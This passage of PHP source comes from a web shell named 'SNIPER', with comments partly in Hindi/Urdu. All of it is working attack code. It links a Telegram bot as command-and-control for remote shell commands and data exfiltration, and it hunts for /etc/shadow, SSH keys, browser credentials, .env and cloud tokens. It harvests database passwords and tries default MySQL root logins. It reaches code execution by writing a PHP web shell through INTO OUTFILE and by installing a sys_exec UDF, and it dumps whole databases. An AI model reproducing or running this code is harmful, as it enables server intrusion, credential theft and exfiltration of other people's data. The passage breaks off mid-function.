                    $cid = (string)($u['message']['chat']['id'] ?? '');
                    if ($cid !== '') { $chatId = $cid; break; }
                }
                if ($chatId === '') $armErr("token OK (@{$botName}) but no chat found.\n>> Open Telegram, message your bot anything (e.g. /start), then press SETUP again.\n>> Or paste your chat ID manually (get it from @userinfobot).");
            }
            $saveCfg(['token' => $token, 'chat_id' => $chatId, 'offset' => 0, 'bot' => $botName]);
            $test = sniper_tg_send($token, $chatId, "\xF0\x9F\x94\x92 SNIPER " . SHELL_VER . " linked\nhost: " . php_uname('n') . "\nos: " . php_uname('s r') . "\n\nAll data exfil + bot commands will arrive here.");
            $armDone("TELEGRAM C2 SETUP COMPLETE\n" . str_repeat('-', 58) . "\n"
                . "bot     : @{$botName}\nchat_id : {$chatId}\n"
                . "test msg: " . (!empty($test['ok']) ? "SENT — check Telegram \xE2\x9C\x93" : 'FAILED — ' . substr((string)($test['description'] ?? ''), 0, 120)) . "\n\n"
                . "next:\n  1. SELECT ITEMS below + SEND — data goes to Telegram one-by-one\n  2. START BOT — background bot: /exec /sysinfo /loot /download commands",
                ['chat_id' => $chatId, 'bot' => $botName]);
        }
        if ($action === 'remove') {
            if ($cfg && !empty($cfg['pid']) && $pidAlive($cfg['pid'])) $armSafe('kill ' . (int)$cfg['pid'] . ' 2>/dev/null');
            @unlink($cfgFile);
            $armDone("TELEGRAM C2 REMOVED\n" . str_repeat('-', 58) . "\ntoken deleted from disk, background bot killed.\n(bot @BotFather me untouched — delete it there if you want)");
        }
        if ($action === 'status') {
            if (!$cfg) $armDone("TELEGRAM C2 STATUS\n" . str_repeat('-', 58) . "\nnot configured — paste bot token and press SETUP");
            $alive = $pidAlive($cfg['pid'] ?? 0);
            $armDone("TELEGRAM C2 STATUS\n" . str_repeat('-', 58) . "\n"
                . "bot     : @" . ($cfg['bot'] ?? '?') . "\n"
                . "token   : " . substr((string)$cfg['token'], 0, 10) . '...' . substr((string)$cfg['token'], -4) . " (masked)\n"
                . "chat_id : " . ($cfg['chat_id'] ?? '?') . "\n"
                . "bot proc: " . ($alive ? 'RUNNING (pid ' . (int)$cfg['pid'] . ') ✓' : 'stopped') . "\n"
                . "cfg     : {$cfgFile} (chmod 600)");
        }
        if ($action === 'start_bot') {
            if (!$cfg) $armErr('run SETUP first');
            if ($pidAlive($cfg['pid'] ?? 0)) $armDone('bot already RUNNING (pid ' . (int)$cfg['pid'] . ')');
            $phpBin = PHP_BINARY ?: 'php';
            $spawnOut = $armSafe('nohup ' . escapeshellarg($phpBin) . ' -f ' . escapeshellarg(__FILE__) . ' -- --tg-poll >/dev/null 2>&1 & echo $!');
            $pid = (int)trim((string)$spawnOut);
            usleep(800000);
            if (!$pidAlive($pid)) $armErr('bot process failed to start — check that CLI php is available (php -v works)');
            $armDone("TELEGRAM BOT STARTED \xE2\x9C\x93\n" . str_repeat('-', 58) . "\npid: {$pid}\n\n"
                . "Open Telegram, chat with your bot:\n"
                . "  /help \xE2\x80\x94 command list\n"
                . "  /exec <cmd> \xE2\x80\x94 run shell command, output comes here\n"
                . "  /sysinfo \xE2\x80\x94 instant system info\n"
                . "  /loot \xE2\x80\x94 passwd + ssh keys drop\n"
                . "  /download /path/file \xE2\x80\x94 any file sent to you\n"
                . "  /stop \xE2\x80\x94 kill bot\n\n"
                . "Runs in background — survives browser close. Only your chat_id is authorized.",
                ['pid' => $pid]);
        }
        if ($action === 'stop_bot') {
            if (!$cfg) $armErr('not configured');
            if (!empty($cfg['pid'])) $armSafe('kill ' . (int)$cfg['pid'] . ' 2>/dev/null');
            unset($cfg['pid']);
            $saveCfg($cfg);
            $armDone("bot stopped. START BOT anytime to re-launch.");
        }
        // ---- LOOT FILE SCAN: sab valuable files (root ki bhi) ----
        if ($action === 'lootscan') {
            $found = [];
            $add = function (string $p) use (&$found) { if ($p !== '' && @is_file($p)) $found[$p] = true; };
            foreach (['/etc/passwd', '/etc/shadow', '/etc/gshadow', '/etc/sudoers', '/etc/group', '/etc/hosts', '/etc/fstab', '/etc/crontab',
                      '/etc/ssh/sshd_config', '/var/lib/mysql/mysql/user.MYD', '/var/lib/mysql/mysql/user.ibd',
                      '/var/run/secrets/kubernetes.io/serviceaccount/token', '/etc/kubernetes/admin.conf', '/etc/kubernetes/kubelet.conf',
                      getenv('HOME') . '/.aws/credentials', '/root/.aws/credentials', getenv('HOME') . '/.kube/config', '/root/.kube/config'] as $f) $add($f);
            [$c, $o] = $armRun('find / -xdev \( -path /proc -o -path /sys -o -path /dev -o -path /run -o -path /snap -o -path /var/lib/docker -o -path /var/lib/mysql -o -path /usr/share -o -path /usr/lib -o -path /usr/src -o -path /boot \) -prune -o -type f -size -100M \( '
                . '-name id_rsa -o -name id_ed25519 -o -name id_ecdsa -o -name id_dsa -o -name authorized_keys -o -name known_hosts '
                . '-o -name .bash_history -o -name .mysql_history -o -name .zsh_history -o -name .python_history '
                . '-o -name logins.json -o -name key4.db -o -name key3.db -o -name "Login Data" -o -name Cookies -o -name "Web Data" '
                . '-o -name wp-config.php -o -name configuration.php -o -name settings.php -o -name database.php -o -name db.inc.php -o -name .env '
                . '-o -name credentials -o -name "*.pem" -o -name "*.p12" -o -name "*.ovpn" -o -name "*.kdbx" \) -print 2>/dev/null | head -150');
            foreach (array_filter(array_map('trim', explode("\n", (string)$o))) as $f) $add($f);
            $wroots = ['/var/www', '/srv', '/opt', '/home', getcwd(), dirname(getcwd())];
            [$c, $o] = $armRun('find ' . implode(' ', array_map('escapeshellarg', array_filter($wroots, 'is_dir'))) . ' -maxdepth 5 -type f -size -100M \( -name "*.sql" -o -name "*.sql.gz" -o -name "*.bak" -o -name "*.dump" -o -name "*.tar.gz" -o -name "*.tgz" -o -name "*.zip" \) 2>/dev/null | head -60');
            foreach (array_filter(array_map('trim', explode("\n", (string)$o))) as $f) $add($f);
            $paths = array_keys($found);
            sort($paths);
            $paths = array_slice($paths, 0, 220);
            $files = []; $nOk = 0; $nRoot = 0;
            foreach ($paths as $p) {
                $ok = @is_readable($p);
                $root = (@fileowner($p) === 0);
                if ($root && !$ok) $nRoot++;
                if ($ok) $nOk++;
                $files[] = ['path' => $p, 'size' => formatBytesHelper((int)@filesize($p)), 'root' => $root, 'ok' => $ok];
            }
            $out = "LOOT FILE SCAN\n" . str_repeat('-', 58) . "\n"
                 . "total valuable files : " . count($files) . "\n"
                 . "readable now         : {$nOk}\n"
                 . "root-locked          : {$nRoot}" . ($nRoot > 0 ? " (ROOT MODE on karke bhi bhej sakte ho)" : "") . "\n\n"
                 . "categories: ssh keys / histories / browser creds / web configs (.env, wp-config...) / backups (.sql, .bak, .zip...) / cloud creds / system files (shadow, sudoers)\n\n"
                 . "[*] Neeche checkbox list me SELECT karo -> SEND SELECTED FILES";
            $armDone($out, ['files' => $files]);
        }
        // ---- send single loot file to telegram ----
        if ($action === 'sendfile') {
            if (!$cfg) $armErr('run SETUP first (no token saved)');
            $path = $armP('path', '');
            if ($path === '' || !@is_file($path)) $armErr('file not found: ' . substr($path, 0, 100));
            $log = [];
            if (@is_readable($path)) { $pushDoc($path, basename($path), $log); $armDone(implode("\n", $log)); }
            if (rootModeOn()) {
                $t = tempnam(sys_get_temp_dir(), 'snr') . '_' . preg_replace('/[^a-zA-Z0-9._-]/', '_', basename($path));
                [$rc] = sudoRun('cp ' . escapeshellarg($path) . ' ' . escapeshellarg($t) . ' 2>/dev/null');
                if ($rc === 0 && @is_file($t)) {
                    $pushDoc($t, basename($path) . ' (root)', $log);
                    @unlink($t);
                    $armDone(implode("\n", $log));
                }
            }
            $armErr('file unreadable — enable ROOT MODE then retry');
        }
        // ---- SQL: auto-connect (creds discovery) ----
        if ($action === 'dbscan') {
            if (!function_exists('mysqli_init')) $armErr('mysqli extension not available');
            $tgConnect = function (string $h, string $u, string $p) {
                $port = 3306; $sock = null;
                if (preg_match('/^([^:]+):(\d+)$/', $h, $m)) { $h = $m[1]; $port = (int)$m[2]; }
                elseif (preg_match('/^localhost:(.+)$/', $h, $m)) { $sock = $m[1]; $h = null; }
                $my = mysqli_init();
                if (!$my) return false;
                $my->options(MYSQLI_OPT_CONNECT_TIMEOUT, 3);
                $ok = @$my->real_connect($h ?: 'localhost', $u, $p, '', $port, $sock);
                return $ok ? $my : false;
            };
            $cands = [];
            $mh = $armP('host', ''); $mu = $armP('user', ''); $mp = $armP('pass', '');
            if ($mh !== '' && $mu !== '') $cands[] = [$mh, $mu, $mp];
            [$c, $o] = $armRun('find ' . escapeshellarg(getcwd()) . ' ' . escapeshellarg(dirname(getcwd())) . ' /var/www /srv -maxdepth 4 -type f \( -iname "wp-config.php" -o -iname "configuration.php" -o -iname "database.php" -o -iname "db.inc.php" -o -iname ".env" -o -iname "settings.php" -o -iname "config.php" \) 2>/dev/null | head -25');
            $cfgFiles = array_values(array_unique(array_filter(array_map('trim', explode("\n", (string)$o)))));
            $out = "SQL AUTO-CONNECT SCAN\n" . str_repeat('-', 58) . "\nconfigs scanned: " . count($cfgFiles) . "\n";
            foreach ($cfgFiles as $f) {
                $fc = @file_get_contents($f);
                if ($fc === false || strlen($fc) > 2097152) continue;
                $du = $dp = $dh = '';
                if (preg_match("/define\s*\(\s*['\"]DB_USER['\"]\s*,\s*['\"]([^'\"]+)['\"]/i", $fc, $m)) $du = $m[1];
                if (preg_match("/define\s*\(\s*['\"]DB_PASSWORD['\"]\s*,\s*['\"]([^'\"]*)['\"]/i", $fc, $m)) $dp = $m[1];
                if (preg_match("/define\s*\(\s*['\"]DB_HOST['\"]\s*,\s*['\"]([^'\"]+)['\"]/i", $fc, $m)) $dh = $m[1];
                if ($du === '' && preg_match("/\\\$dbuser\s*=\s*['\"]([^'\"]+)['\"]/i", $fc, $m)) $du = $m[1];
                if ($dp === '' && preg_match("/\\\$dbpass(word)?\s*=\s*['\"]([^'\"]*)['\"]/i", $fc, $m)) $dp = $m[2];
                if ($du === '' && preg_match("/DB_USERNAME\s*=\s*(.+)/i", $fc, $m)) $du = trim(trim($m[1]), "\"' ");
                if ($dp === '' && preg_match("/DB_PASSWORD\s*=\s*(.+)/i", $fc, $m)) $dp = trim(trim($m[1]), "\"' ");
                if ($du === '' && preg_match("/['\"]username['\"]\s*=>\s*['\"]([^'\"]+)['\"]/i", $fc, $m)) $du = $m[1];
                if ($dp === '' && preg_match("/['\"]password['\"]\s*=>\s*['\"]([^'\"]*)['\"]/i", $fc, $m)) $dp = $m[1];
                if ($du === '' && preg_match("/public\s+\\\$user\s*=\s*['\"]([^'\"]+)['\"]/i", $fc, $m)) $du = $m[1];
                if ($dp === '' && preg_match("/public\s+\\\$password\s*=\s*['\"]([^'\"]*)['\"]/i", $fc, $m)) $dp = $m[1];
                if ($du === '' && preg_match("#mysql://([^:]+):([^@]*)@([\w.-]+)#", $fc, $m)) { $du = $m[1]; $dp = $m[2]; $dh = $m[3]; }
                if ($du !== '') {
                    $hosts = ($dh !== '') ? [$dh] : ['localhost', '127.0.0.1'];
                    foreach ($hosts as $hh) $cands[] = [$hh, $du, $dp];
                    $out .= "  [+] {$f}: user={$du} pass=" . ($dp !== '' ? '***set***' : '(empty)') . " host={$hh}\n";
                }
            }
            foreach ([['localhost', 'root', ''], ['localhost', 'root', 'root'], ['localhost', 'root', 'mysql'], ['localhost', 'root', 'password'], ['localhost', 'root', 'toor']] as $dflt) $cands[] = $dflt;
            $seen = []; $working = null; $wOut = '';
            $out .= "\ntrying " . count($cands) . " candidate logins (3s timeout each)...\n";
            foreach ($cands as $cd) {
                [$h, $u, $p] = $cd;
                $k = "{$h}|{$u}|{$p}";
                if (isset($seen[$k])) continue;
                $seen[$k] = true;
                $my = $tgConnect($h, $u, $p);
                if (!$my) continue;
                $ver = mysqli_get_server_info($my);
                $out .= "  [\xE2\x9C\x93] LOGIN OK: {$u}@{$h} ({$ver})\n";
                $dbs = [];
                $r = @mysqli_query($my, 'SHOW DATABASES');
                if ($r) while ($row = mysqli_fetch_row($r)) {
                    if (!in_array($row[0], ['information_schema', 'performance_schema', 'sys'], true)) $dbs[] = (string)$row[0];
                }
                $out .= "      databases: " . ($dbs ? implode(', ', $dbs) : '(none)') . "\n";
                if ($working === null) { $working = ['host' => $h, 'user' => $u, 'pass' => $p]; $wOut = $dbs; }
                mysqli_close($my);
            }
            if ($working === null) {
                $out .= "\n[x] koi login kaam nahi kiya — SQL section me host/user/pass manually daal ke BROWSE DB try karo\n"
                     . "    (common creds bhi try kiye: root empty/root/mysql/password/toor)";
                $armDone($out);
            }
            $out .= "\n========================================\n[\xE2\x9C\x93] WORKING CREDS (auto-filled): {$working['user']}@{$working['host']}\n"
                 . "next: BROWSE DB dabao (ya DB name me likh ke) — tables dekhoge, click karke data dekho\n"
                 . "RCE CHECK dabao — SQL se RCE possible hai ya nahi, apne aap test hoga";
            $armDone($out, ['creds' => $working, 'dbs' => $wOut]);
        }
        // ---- SQL: list tables ----
        if ($action === 'dbtables') {
            if (!function_exists('mysqli_init')) $armErr('mysqli not available');
            $my = @mysqli_connect($armP('host', 'localhost'), $armP('user', 'root'), $armP('pass', ''));
            if (!$my) $armErr('connect failed: ' . (string)mysqli_connect_error() . ' — AUTO-CONNECT try karo ya creds check karo');
            $db = $armP('db', '');
            if ($db === '') $armErr('DB name chahiye — AUTO-CONNECT se db chips click karo ya naam likho');
            $r = @mysqli_query($my, "SELECT table_name, table_rows FROM information_schema.tables WHERE table_schema = '" . mysqli_real_escape_string($my, $db) . "' ORDER BY table_name");
            if (!$r) $armErr('query failed: ' . (string)mysqli_error($my));
            $tables = []; $rows = [];
            while ($row = mysqli_fetch_assoc($r)) { $tables[] = (string)$row['table_name']; $rows[] = $row; }
            if (!$tables) $armErr("DB '{$db}' me koi table nahi mila");
            $out = "DB: {$db} — " . count($tables) . " tables\n" . str_repeat('-', 58) . "\n";
            foreach ($rows as $row) $out .= "  " . str_pad((string)$row['table_name'], 34) . " ~" . $row['table_rows'] . " rows\n";
            $out .= "\n[*] table chip click karo — data dikhega (LIMIT 50)";
            mysqli_close($my);
            $armDone($out, ['tables' => $tables]);
        }
        // ---- SQL: view table data ----
        if ($action === 'dbrows') {
            if (!function_exists('mysqli_init')) $armErr('mysqli not available');
            $my = @mysqli_connect($armP('host', 'localhost'), $armP('user', 'root'), $armP('pass', ''));
            if (!$my) $armErr('connect failed: ' . (string)mysqli_connect_error());
            $db = $armP('db', ''); $table = $armP('table', '');
            if ($db === '' || $table === '') $armErr('db + table dono chahiye');
            if (!@mysqli_select_db($my, $db)) $armErr('db select failed: ' . (string)mysqli_error($my));
            $safeT = '`' . str_replace('`', '', $table) . '`';
            $cnt = 0;
            $r = @mysqli_query($my, "SELECT COUNT(*) AS c FROM {$safeT}");
            if ($r) { $row = mysqli_fetch_assoc($r); $cnt = (int)$row['c']; }
            $r = @mysqli_query($my, "SELECT * FROM {$safeT} LIMIT 50");
            if (!$r) $armErr('query failed: ' . (string)mysqli_error($my));
            $fields = [];
            while ($f = mysqli_fetch_field($r)) $fields[] = $f->name;
            $out = "TABLE: {$db}.{$table} — total {$cnt} rows (first 50)\n" . str_repeat('-', 58) . "\n";
            $cut = function ($x, $n) { $x = (string)$x; if (strlen($x) > $n) $x = (function_exists('mb_strcut') ? mb_strcut($x, 0, $n - 3) : substr($x, 0, $n - 3)) . '...'; return $x; };
            $out .= implode(' | ', array_map(function ($x) use ($cut) { return $cut($x, 38); }, $fields)) . "\n" . str_repeat('-', 58) . "\n";
            $n = 0;
            while ($row = mysqli_fetch_assoc($r)) {
                $out .= implode(' | ', array_map(function ($x) use ($cut) { return $cut($x, 38); }, $row)) . "\n";
                if (++$n >= 50) break;
            }
            mysqli_free_result($r);
            mysqli_close($my);
            $armDone($out . "\n[*] full dump chahiye to SQL creds me DB = {$db} daal ke 'dbdump' item SEND karo");
        }
        // ---- SQL: AUTO RCE CHECK (webshell via OUTFILE + UDF) ----
        if ($action === 'dbrce') {
            if (!function_exists('mysqli_init')) $armErr('mysqli not available');
            $my = @mysqli_connect($armP('host', 'localhost'), $armP('user', 'root'), $armP('pass', ''));
            if (!$my) $armErr('connect failed: ' . (string)mysqli_connect_error() . ' — pehle AUTO-CONNECT chalao');
            $rep = [];
            $L = function (string $s) use (&$rep) { $rep[] = $s; };
            $ver = (string)mysqli_get_server_info($my);
            $cu = '';
            $r = @mysqli_query($my, 'SELECT current_user() AS cu'); if ($r) { $row = mysqli_fetch_assoc($r); $cu = (string)$row['cu']; }
            $sfp = '(unknown)'; $r = @mysqli_query($my, "SHOW VARIABLES LIKE 'secure_file_priv'");
            if ($r) { $row = mysqli_fetch_row($r); $v = ($row === null) ? null : $row[1]; $sfp = (($v === null) || ($v === '')) ? '(empty — writes anywhere)' : (string)$v; }
            elseif (mysqli_errno($my)) $sfp = '(cannot read)';
            $pd = ''; $r = @mysqli_query($my, "SHOW VARIABLES LIKE 'plugin_dir'");
            if ($r) { $row = mysqli_fetch_row($r); $pd = $row ? (string)$row[1] : ''; }
            $filePriv = '?';
            $r = @mysqli_query($my, "SELECT File_priv FROM mysql.user WHERE User = SUBSTRING_INDEX('{$cu}','@',1)");
            if ($r) { $row = mysqli_fetch_row($r); $filePriv = $row ? (string)$row[0] : '?'; }
            $L("SQL RCE CHECK — {$ver}");
            $L(str_repeat('-', 58));
            $L("current_user    : {$cu}");
            $L("FILE privilege  : " . ($filePriv === 'Y' ? "YES \xE2\x9C\x93" : ($filePriv === 'N' ? 'no' : $filePriv)));
            $L("secure_file_priv: {$sfp}");
            $L("plugin_dir      : " . ($pd !== '' ? $pd : '(unknown)'));
            $rce = false;
            // ===== PATH A: webshell via INTO OUTFILE =====
            $L("");
            $L("== PATH A: webshell via SELECT ... INTO OUTFILE ==");
            $webroots = [];
            foreach ([dirname(__FILE__), getcwd(), dirname(getcwd()), '/var/www/html', '/var/www', '/usr/share/nginx/html', '/srv/http', '/srv/www', '/var/www/html/wp-content/uploads'] as $wr) {
                if ($wr !== '' && @is_dir($wr)) $webroots[] = $wr;
            }
            $wsPath = '';
            if ($filePriv !== 'Y') {
                $L("  [x] FILE privilege nahi — OUTFILE rasta band (is user se)");
            } else {
                $rand = substr(md5(uniqid('', true)), 0, 8);
                $testName = '.sn-' . $rand . '.php';
                $shell = '<?php if(isset($_POST["p"])&&$_POST["p"]==="' . AUTH_PASSWORD . '"&&isset($_POST["c"])){echo "<pre>";system($_POST["c"]);echo "</pre>";} ?>';
                foreach ($webroots as $wr) {
                    $target = rtrim($wr, '/') . '/' . $testName;
                    $sql = "SELECT '" . $shell . "' INTO OUTFILE '" . str_replace("'", "''", $target) . "'";
                    if (@mysqli_query($my, $sql)) { $wsPath = $target; break; }
                }
                if ($wsPath !== '' && @file_exists($wsPath) && strpos((string)@file_get_contents($wsPath), 'system') !== false) {
                    $rel = basename(dirname($wsPath)) . '/' . basename($wsPath);
                    $L("  [\xE2\x9C\x93] WEB SHELL LIKH DIYA: {$wsPath}");
                    $L("      use: curl -d \"p=" . AUTH_PASSWORD . "&c=id\" http://HOST/" . basename($wsPath));
                    $L("      (password-protected mini shell — SNIPER ka password use karta hai)");
                    $rce = true;
                } else {
                    $L("  [x] OUTFILE write nahi hua webroot me: " . substr((string)mysqli_error($my), 0, 120));
                }
            }
            // ===== PATH B: UDF sys_exec =====
            $L("");
            $L("== PATH B: UDF backdoor (sys_exec) ==");
            if ($pd === '' || !@is_dir($pd)) {
                $L("  [x] plugin_dir nahi mila/accessible");
            } else {
                $arch = (PHP_INT_SIZE >= 8) ? '64' : '32';
                $bin = sniper_udf_blob($arch);
                $soName = 'sniper_udf' . $arch . '.so';
                $dest = rtrim($pd, '/') . '/' . $soName;
                $written = false; $method = '';
                if (@is_writable($pd)) {
                    $written = (@file_put_contents($dest, $bin) !== false);
                    if ($written) $method = 'direct write (plugin_dir writable by web user)';
                }
                if (!$written && rootModeOn()) {
                    $t = tempnam(sys_get_temp_dir(), 'sudf');
                    @file_put_contents($t, $bin);
                    [$rcp] = sudoRun('cp ' . escapeshellarg($t) . ' ' . escapeshellarg($dest) . ' 2>/dev/null');
                    @unlink($t);
                    if ($rcp === 0) { $written = true; $method = 'root mode sudo cp'; }
                }
                if (!$written && $filePriv === 'Y') {
                    $sql = "SELECT UNHEX('" . bin2hex($bin) . "') INTO DUMPFILE '" . str_replace("'", "''", $dest) . "'";
                    if (@mysqli_query($my, $sql)) { $written = true; $method = 'SELECT UNHEX ... INTO DUMPFILE'; }
                }
                if (!$written) {
                    $L("  [x] .so plugin_dir me nahi likh sakte (dir not writable, root mode off, DUMPFILE blocked)");
                } else {
                    $L("  [+] library written: {$dest} ({$method})");
                    @mysqli_query($my, 'DROP FUNCTION IF EXISTS sys_exec');
                    @mysqli_query($my, 'DROP FUNCTION IF EXISTS sys_eval');
                    $ok1 = @mysqli_query($my, "CREATE FUNCTION sys_exec RETURNS string SONAME '{$soName}'");
                    $ok2 = @mysqli_query($my, "CREATE FUNCTION sys_eval RETURNS string SONAME '{$soName}'");
                    if (!$ok1 && !$ok2) {
                        $L("  [x] CREATE FUNCTION fail: " . (string)mysqli_error($my));
                    } else {
                        $names = [];
                        if ($ok1) $names[] = 'sys_exec'; if ($ok2) $names[] = 'sys_eval';
                        $L("  [\xE2\x9C\x93] UDF CREATED: " . implode(', ', $names));
                        $testFile = sys_get_temp_dir() . '/.sn_tg_rce_' . substr(md5(uniqid('', true)), 0, 6);
                        @mysqli_query($my, "SELECT sys_exec(" . (strlen((string)$testFile) ? "'" . str_replace("'", "''", 'id > ' . $testFile) . "'" : "''") . ")");
                        usleep(500000);
                        if (@file_exists($testFile)) {
                            $L("  [\xE2\x9C\x93] EXECUTION TEST PASSED — file bana: {$testFile}");
                            @unlink($testFile);
                            $rce = true;
                        } else {
                            $r = @mysqli_query($my, "SELECT sys_eval('id') AS o");
                            if ($r) { $row = mysqli_fetch_assoc($r); $outp = trim((string)($row['o'] ?? '')); if ($outp !== '') { $L("  [\xE2\x9C\x93] sys_eval('id') = {$outp}"); $rce = true; } }
                        }
                        if (!$rce) $L("  [x] function bana par execute test fail (DB user ka shell access?)");
                    }
                }
            }
            $L("");
            $L(str_repeat('=', 58));
            $L($rce ? "VERDICT: SQL \xE2\x86\x92 RCE CONFIRMED \xE2\x9C\x93\ntum ab DB creds se bhi OS commands chala sakte ho" : "VERDICT: is setup se SQL RCE nahi mila\n(FILE priv / secure_file_priv / plugin_dir sab block)");
            mysqli_close($my);
            $armDone(implode("\n", $rep));
        }
        // ---- SQL DUMP -> browser download (full db ya selected tables) ----
        if ($action === 'dbdumpdl') {
            if (!function_exists('mysqli_connect')) $armErr('mysqli not available');
            $dhost = $armP('host', 'localhost');
            $duser = $armP('user', 'root');
            $dpass = $armP('pass', '');
            $ddb = $armP('db', '');
            $tblSel = array_values(array_filter(array_map('trim', explode(',', (string)$armP('tables', '')))));
            $port = 3306;
            if (preg_match('/^([^:]+):(\d+)$/', $dhost, $mm)) { $dhost = $mm[1]; $port = (int)$mm[2]; }
            $my = @mysqli_connect($dhost, $duser, $dpass, '', $port);
            if (!$my) $armErr('connect failed: ' . (string)mysqli_connect_error() . ' — pehle AUTO-CONNECT chalao');
            if ($tblSel && $ddb === '') { mysqli_close($my); $armErr('selected tables ke liye DB name bhi chahiye'); }
            $lootDir = getcwd() . '/.sniper-loot';
            if (!@is_dir($lootDir)) @mkdir($lootDir, 0755, true);
            $label = ($ddb !== '') ? preg_replace('/[^a-zA-Z0-9._-]/', '_', $ddb) : 'all-databases';
            $file = $lootDir . '/dbdump-' . $label . '-' . date('Ymd-His') . '.sql';
            $method = '';
            $bin = trim((string)$armSafe('command -v mysqldump'));
            if ($bin !== '') {
                $args = ' -h ' . escapeshellarg($dhost) . ' -P ' . $port . ' -u ' . escapeshellarg($duser) . ' --single-transaction --skip-lock-tables';
                $args .= ($ddb !== '') ? ' --databases ' . escapeshellarg($ddb) : ' --all-databases';
                foreach ($tblSel as $t) $args .= ' ' . escapeshellarg($t);
                $armSafe('MYSQL_PWD=' . escapeshellarg($dpass) . ' ' . escapeshellarg($bin) . $args . ' > ' . escapeshellarg($file) . ' 2>/dev/null');
                if (@is_file($file) && (int)@filesize($file) > 10) $method = 'mysqldump binary';
            }
            if ($method === '') {
                @unlink($file);
                $fh = @fopen($file, 'w');
                if (!$fh) { mysqli_close($my); $armErr('dump file likh nahi sakte: ' . $file); }
                fwrite($fh, "-- sniper db dump " . date('c') . " scope=" . ($tblSel ? implode(',', $tblSel) : ($ddb !== '' ? $ddb : 'ALL')) . "\nSET FOREIGN_KEY_CHECKS=0;\n");
                $dbs = [];
                if ($ddb !== '') $dbs = [$ddb];
                else { $r = @mysqli_query($my, 'SHOW DATABASES'); if ($r) while ($row = mysqli_fetch_row($r)) if (!in_array($row[0], ['information_schema', 'performance_schema', 'sys'], true)) $dbs[] = (string)$row[0]; }
                $clean = function ($s) { return str_replace('`', '', (string)$s); };
                foreach ($dbs as $d) {
                    if (!@mysqli_select_db($my, $d)) continue;
                    fwrite($fh, "\n-- ===== DATABASE {$d} =====\nCREATE DATABASE IF NOT EXISTS `{$d}`;\nUSE `{$d}`;\n");
                    $tr = @mysqli_query($my, 'SHOW TABLES');
                    if (!$tr) continue;
                    while ($trow = mysqli_fetch_row($tr)) {
                        $t = $clean($trow[0]);
                        if ($tblSel && !in_array($t, $tblSel, true)) continue;
                        $cr = @mysqli_query($my, "SHOW CREATE TABLE `{$t}`");
                        if ($cr) { $c3 = mysqli_fetch_assoc($cr); fwrite($fh, "\nDROP TABLE IF EXISTS `{$t}`;\n" . $c3['Create Table'] . ";\n"); }
                        $sel = @mysqli_query($my, "SELECT * FROM `{$t}`");
                        if (!$sel) continue;
                        while ($r2 = mysqli_fetch_assoc($sel)) {
                            $cols = '`' . implode('`, `', array_map($clean, array_keys($r2))) . '`';
                            $vals = implode(',', array_map(function ($v) use ($my) { return ($v === null) ? 'NULL' : "'" . mysqli_real_escape_string($my, (string)$v) . "'"; }, array_values($r2)));
                            fwrite($fh, "INSERT INTO `{$t}` ({$cols}) VALUES ({$vals});\n");
                        }
                    }
                }
                fwrite($fh, "\nSET FOREIGN_KEY_CHECKS=1;\n");
                fclose($fh);
                $method = 'php fallback dumper';
            }
            $size = (int)@filesize($file);
            if ($size === 0) { @unlink($file); mysqli_close($my); $armErr('dump empty galat? — creds/db check karo'); }
            mysqli_close($my);
            $scope = $tblSel ? count($tblSel) . ' selected tables' : ($ddb !== '' ? "db '{$ddb}'" : 'ALL databases');
            $armDone("DB DUMP READY \xE2\x9C\x93\n" . str_repeat('-', 58) . "\n"
                . "scope : {$scope}\n"
                . "file  : {$file}\n"
                . "size  : " . formatBytesHelper($size) . "\n"
                . "method: {$method}\n\n"
                . "[*] neeche DOWNLOAD button se browser me save karo",
                ['files' => [['path' => $file, 'size' => $size, 'ok' => true]], 'download' => '?download_file=' . rawurlencode($file)]);
        }

        if ($action !== 'send') $armErr('unknown action');

        // ---- send individual data item ----
        if (!$cfg) $armErr('run SETUP first (no token saved)');
        $item = $armP('item', '');
        $log = [];
        switch ($item) {
            case 'sysinfo': {
                $t = "SNIPER sysinfo \xE2\x80\x94 " . date('c') . "\n" . str_repeat('-', 30) . "\n";
                $t .= "host: " . php_uname('n') . "\nos: " . php_uname('s') . ' ' . php_uname('r') . ' (' . php_uname('m') . ")\n";
                [, $o] = $armRun('hostname -I 2>/dev/null; ip -o addr 2>/dev/null | head -8');
                $t .= "network:\n" . $o . "\n";
                [, $o] = $armRun('uptime; echo; free -m | head -3; echo; df -h | head -8');
                $t .= $o . "\n";
                [, $o] = $armRun('who; echo; ss -tlnp 2>/dev/null | head -20');
                $t .= "sessions + listeners:\n" . $o;
                $push('SYSTEM INFO', $t, $log);
                break;
            }
            case 'passwd': {
                $c2 = @file_get_contents('/etc/passwd');
                if ($c2 === false) { $log[] = '  [x] /etc/passwd unreadable (weird!)'; break; }
                $push('/etc/passwd', $c2, $log);
                break;
            }
            case 'shadow': {
                $c2 = @file_get_contents('/etc/shadow');
                if ($c2 === false && rootModeOn()) { [$rc, $ro] = sudoRun('cat /etc/shadow 2>/dev/null'); if ($rc === 0) $c2 = $ro; }
                if ($c2 === false) { $log[] = '  [x] /etc/shadow needs ROOT MODE — enable it and resend'; break; }
                $push('/etc/shadow', $c2, $log);
                break;
            }
            case 'sudoers': {
                $c2 = @file_get_contents('/etc/sudoers');
                if ($c2 === false && rootModeOn()) { [$rc, $ro] = sudoRun('cat /etc/sudoers 2>/dev/null'); if ($rc === 0) $c2 = $ro; }
                if ($c2 === false) { $log[] = '  [x] /etc/sudoers needs ROOT MODE — enable it and resend'; break; }
                [, $o] = $armRun('cat /etc/sudoers.d/* 2>/dev/null');
                $push('/etc/sudoers + sudoers.d', $c2 . "\n\n== sudoers.d ==\n" . $o, $log);
                break;
            }
            case 'sshkeys': {
                [$c2, $o] = $armRun('ls /root/.ssh/id_rsa /root/.ssh/id_ed25519 /root/.ssh/authorized_keys /home/*/.ssh/id_rsa /home/*/.ssh/id_ed25519 /home/*/.ssh/authorized_keys 2>/dev/null');
                $files = array_values(array_filter(array_map('trim', explode("\n", (string)$o))));
                if (!$files) { $log[] = '  [x] no ssh keys found'; break; }
                $loot = getcwd() . '/.sniper-loot/tg-ssh-' . date('Ymd-His');
                @mkdir($loot, 0755, true);
                foreach ($files as $i => $f) {
                    $dest = $loot . '/key' . str_pad((string)$i, 2, '0', STR_PAD_LEFT) . '_' . preg_replace('/[^a-zA-Z0-9._-]/', '_', basename($f));
                    $ok = @copy($f, $dest);
                    if (!$ok && rootModeOn()) { [$rc] = sudoRun('cp ' . escapeshellarg($f) . ' ' . escapeshellarg($dest) . ' 2>/dev/null'); $ok = ($rc === 0); }
